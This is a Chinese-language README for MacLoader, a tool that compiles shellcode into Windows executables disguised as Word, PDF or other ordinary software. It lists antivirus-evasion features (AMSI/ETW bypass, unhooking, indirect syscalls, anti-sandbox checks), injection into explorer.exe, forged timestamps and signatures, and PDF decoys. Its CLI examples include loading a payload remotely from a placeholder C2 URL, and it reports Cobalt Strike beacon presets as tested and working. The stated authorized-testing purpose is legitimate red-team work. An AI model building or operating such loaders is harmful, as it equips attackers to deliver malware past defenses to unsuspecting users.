<div align="center">

<img src="docs/assets/logo.png" width="120" alt="MacLoader">

# MacLoader

### 在 macOS 上把一段 shellcode 编译成「看起来像正经软件」的 Windows exe。本地跑，不联网。

![macOS](https://img.shields.io/badge/macOS-11%2B-black?logo=apple)
![Universal](https://img.shields.io/badge/Universal-Apple_Silicon_%2B_Intel-black?logo=apple)
![Windows](https://img.shields.io/badge/Windows-10%2B-0078D6?logo=windows11)
![Version](https://img.shields.io/badge/version-1.6.0-brightgreen)
[![CI](https://github.com/lzhcxy/MacLoader/actions/workflows/ci.yml/badge.svg)](https://github.com/lzhcxy/MacLoader/actions/workflows/ci.yml)
[![Docs](https://img.shields.io/badge/%E6%96%87%E6%A1%A3-CLI_%2B_%E5%BC%80%E5%8F%91-A9C4FF)](docs/CLI.md)

</div>

---

## 为什么做这个

写一个能落地的 Windows 载荷，难的从来不是 shellcode。

难的是 exe 本身：图标要像，版本信息要像，时间戳要对，签名要有，资源不能空着。
少一样，静态引擎就多一条命中。手工做一遍半小时，换十组配置就是一天。

MacLoader 把这些收进一个窗口，一分钟出一个能拿出去测的样本。

## MacLoader 做什么

给它一段 shellcode，它调 `mingw-w64` 交叉编译出 Windows PE：图标、版本信息、
证书主题三者自洽，双击后按你选的方式在内存里跑载荷，磁盘上不留明文件。

构建逻辑全在 Rust 侧，界面是 Tauri 2 的 WKWebView。不联网，不上传样本，
证书、密钥、构建记录都留在本机。

---

## 功能

- 🎯 **六种编码形态。** `uuid`、`b64`、`b32`、分块变密钥、随机分块、原样，选完不用管 C 源码长什么样。
- 🧵 **执行方式。** `direct`、`fiber` 经 CS beacon 虚机实测上线；`callback` 实测失败已在 UI 标红。配四组实测成功组合的预设，一键套用。
- 🛡️ **内存保护默认 RX。** 写完立刻降权，产物里不留 RWX 节。
- 💉 **五种注入。** `none`、`remote`、`apc`、`earlybird`、`section`（section 映射：不调 `WriteProcessMemory`，payload 以 `PAGE_EXECUTE_READ` 直接落进目标），目标进程可改，默认 `explorer.exe`。
- 📦 **三种输出形态。** exe；dll（侧载或 `rundll32`，导出 `Run`/`Load`）；hta（PowerShell 反射加载）。
- 🎨 **七个内置图标。** 记事本、Word、Excel、PPT、PDF 三款，也能丢进自己的 ico、png、jpg。
- 📄 **资源像真的。** 中英双语 `VERSIONINFO`、manifest 提权级别、元数据预设（adobe / office / chrome）、内嵌 PDF 诱饵。
- 🕰️ **时间戳可造。** 无、指定、随机近两年；PE 头和文件时间一起改，不会自相矛盾。
- ✍️ **Authenticode 自签名。** 证书按主题缓存；也支持外部 pfx、`sha1`/`sha256`、多 TSA 重试，签完回读验证。
- 🥷 **九项免杀增强 + 一项反沙箱扩展。** unhook、间接系统调用、模块踩踏、etw、etwti、amsi、磁盘序列号，外加 `amsi_hwbp`/`etw_hwbp`（硬件断点式，不写代码字节）与 `antiext`（用户名/磁盘/时钟/注册表/鼠标五项弱特征），逐项独立开关。
- 🕶️ **字符串去明文与每构建多态。** 生成期把 API 名字面量换成编译期哈希常量、把黑名单/远程 URL 换成 XOR 密文表、把文件内私有函数名整体随机化 —— 产物里不再有 `VirtualAlloc` 这类明文串。
- 👀 **反分析四类检测。** hypervisor、进程、窗口、空闲；严格模式全开。
- 🧪 **动态验证不引爆（命令行）。** wine、本机、自定义命令三档后端，只验证 loader 链路走没走通。
- 📊 **实验库。** 每次构建与验证落 JSONL，`--history` / `--stats` 按参数分组统计通过率。
- 🚪 **投放门禁 v2 + 反沙箱。** 多规则 `;` 分隔，支持 `require` / `forbid` / `sha256:` 内容校验 / `minsize:` 大小下限；前置到下载/解密之前执行，沙箱里不留网络特征。反分析升级为七项加权评分 + 可配置阈值/延迟退出。
- 🧩 **分离加载。** `load_mode=local`：exe 内只放路径与解密材料，加密载荷单独投放，HMAC-SHA256 防替换；`payload.url` / `payload.path` 侧载可免重编译改配置。
- 🌐 **远程加载 v2。** WinHTTP（替代 WinINet）+ DLL/API 名 XOR 隐藏 + HMAC 完整性校验 + 首连 beacon 延迟。
- 🧭 **运行追踪。** `--trace` 把构建阶段、耗时、错误码落成 JSONL，排查「为什么这次不一样」。
- 💻 **无界面模式。** 全部能力都有命令行入口，批量生成、验证、统计都能脚本跑。
- 🔁 **可复现构建。** `MACLOADER_SEED` 固定随机序列，同配置产出逐字节相同。

> **组合校验**：`arch=x86` + `--harden` 会被直接拒绝（免杀项全部依赖 x64 直接系统调用，
> 旧版是在 x86 下静默忽略），`stomp` 与 `protect=rwx/auto` 互斥，`inject=section` 仅 x64。
> `--emit dll` 支持 `--load remote`/`local`，`--emit hta` 会逐项列出被忽略的选项（不再静默丢弃）。

> 需要 macOS 11 或更新（Tauri 2 的下限）。构建 Windows exe 要装 `mingw-w64`，
> 签名要装 `osslsigncode`，两条 `brew install` 解决。Windows 上跑的是同一套代码，
> 产物叫 `WinLoader.exe`，依赖换成 MSYS2，界面与参数完全一致。

---

## 看起来什么样

<p align="center">
  <img src="docs/assets/01-main-light.png" width="820" alt="MacLoader 主界面">
</p>

<p align="center">
  C2 免杀：载荷、目标、编码与执行、资源与签名，单栏竖排，一屏一屏往下读；底栏常驻当前配置摘要。
</p>

<p align="center">
  <img src="docs/assets/02-main-dark.png" width="820" alt="深色主题">
</p>

<p align="center">
  深色主题：黑底、浅色主按钮，卡片靠 1px 边框分界而不是靠阴影。
</p>

<p align="center">
  <img src="docs/assets/03-log-drawer.png" width="820" alt="编译日志抽屉">
</p>

<p align="center">
  编译日志抽屉：右侧可收起，浅色底等宽字，跟整窗一个调子。
</p>

<p align="center">
  <img src="docs/assets/04-sidebar-collapsed.png" width="820" alt="侧栏收起">
</p>

<p align="center">
  侧栏收起后主内容区居中加宽，窄窗口下不挤压卡片。
</p>

---

## 装上

### 依赖

```bash
brew install mingw-w64 osslsigncode
```

第一个是交叉编译器（含 x64、x86、windres），第二个是签名与时间戳。
`osslsigncode` 不装也能用，只是跳过签名。缺依赖时 app 会自己弹引导页，
点「一键安装」走 Homebrew，装完点「重新检测」。

### 构建

```bash
cd MacLoader-build/src-tauri
cargo tauri build
# → src-tauri/target/release/bundle/macos/MacLoader.app
```

产物是 ad-hoc 签名的，第一次打开会被 Gatekeeper 拦。系统设置 → 隐私与安全性，
滚到底点「仍要打开」即可。想校验这次构建的前端资源真的进了二进制：

```bash
cd .. && ./tools/verify.sh
```

---

## 三步出一个样本

打开 app，左侧「C2 免杀」，载荷卡片点**浏览**选一个 `.bin`，顶栏点**生成 exe**。

右侧日志抽屉展开，从工具探测到编译到签名一步步写下来；底部摘要给出这次用的
编码、执行方式、保护级别、资源与签名状态。产物默认落在当前目录，文件名默认
`loader.exe`。

想换口味就点预设：标准组(chunk)、b32、chunk_r、stomp，四组都是 CS beacon
虚机实测成功上线的组合（2026-11-18），不是拍脑袋的默认值。实测失败的
raw 编码、callback 执行、protect=auto/rwx 已从预设中剔除并在界面标红提示。

---

## 命令行

界面之外的能力一样齐，适合批量和自动化。

```bash
# 单次构建
macloader --cli --payload p.bin --out-dir out --name loader.exe

# 投放门禁：目标机必须有 license.dat 才执行
macloader --cli --payload p.bin --out-dir out --guard license.dat
macloader --cli --payload p.bin --out-dir out --guard sandbox.txt --guard-mode forbid

# 多规则门禁 + 加权反沙箱 + 远程加载
macloader --cli --payload p.bin --url https://c2.example/payload --load remote \
  --guard 'license.dat; sandbox.tag:forbid' --anti-action weighted --anti-threshold 70 \
  --beacon-delay 60000

# 分离加载：exe 与加密载荷分离投放
macloader --cli --payload p.bin --load local --local-path payload.bin --cipher chacha20

# DLL / HTA
macloader --cli --payload p.bin --out-dir out --emit dll --cipher chacha20 --inject earlybird
macloader --cli --payload p.bin --out-dir out --emit hta

# 动态验证，不执行载荷
macloader --cli --verify out/loader.exe --verify-backend wine

# 实验库 / 构建追踪 / 模块表
macloader --cli --history 20
macloader --cli --stats harden
macloader --cli --payload p.bin --out-dir out --trace
macloader --cli --modules

# 配置中心
macloader --cli --config
macloader --cli --config-export my.toml
macloader --cli --config-import my.toml --config-merge

# 批量：数组，或 {base, items}
macloader --cli --batch jobs.json
```

全部参数、取值域与默认值在 [docs/CLI.md](docs/CLI.md)，程序内 `macloader --help` 同源。

---

## 怎么工作的

macOS 上没有 mingw，也不该有。所以真正的编译发生在子进程里：app 把 payload
编码成 C 源码，生成 `.rc` 资源与 manifest，写一份临时工程，调 `mingw-w64`
交叉编译，再用 `osslsigncode` 签名，最后回读 PE 与签名摘要做一遍自检。

前端只负责收集参数和展示日志，参数结构直接映射到 Rust 侧的 `GenOpts`。
`tauri-codegen` 把 `dist/` 整个目录嵌进二进制，所以 app 是单文件分发，
改了前端要重新构建才会生效。

`builder/` 按职责拆成 22 个模块：编码、资源、PE、签名、验证、实验、
输出形态、载荷转换、配置、追踪、错误、注册表、临时目录。想改哪一块，读一个文件就够。

---

## 文档

- [使用手册](MacLoader-build/使用手册.md)：界面逐页说明、各模块参数、常见问题。
- [命令行参考](docs/CLI.md)：全部参数、取值、默认值、组合示例。
- [开发须知](docs/开发.md)：源码树职责、构建校验、改前端的坑、`_backup` 回退。
- [WinLoader 说明](MacLoader-build/dist-windows/使用说明-Windows.md)：Windows 版依赖与差异。
- [排版模板](docs/风格模板.md)：这份 README 用的排版骨架，别的项目可复用。

---

## 免责声明

MacLoader 只用于已授权的安全测试、红队演练与防御研究。

- 只在你有明确书面授权的目标上使用。未授权使用可能触犯法律。
- 产物自带的自签名证书不会被任何系统信任，也不构成合法代码签名。
- 不要把生成的样本、凭证或实验记录外发。
- 使用本项目造成的任何后果由使用者自行承担。

---

Made by [sys0ne](https://github.com/lzhcxy). 有问题开 issue，或者直接提 PR。
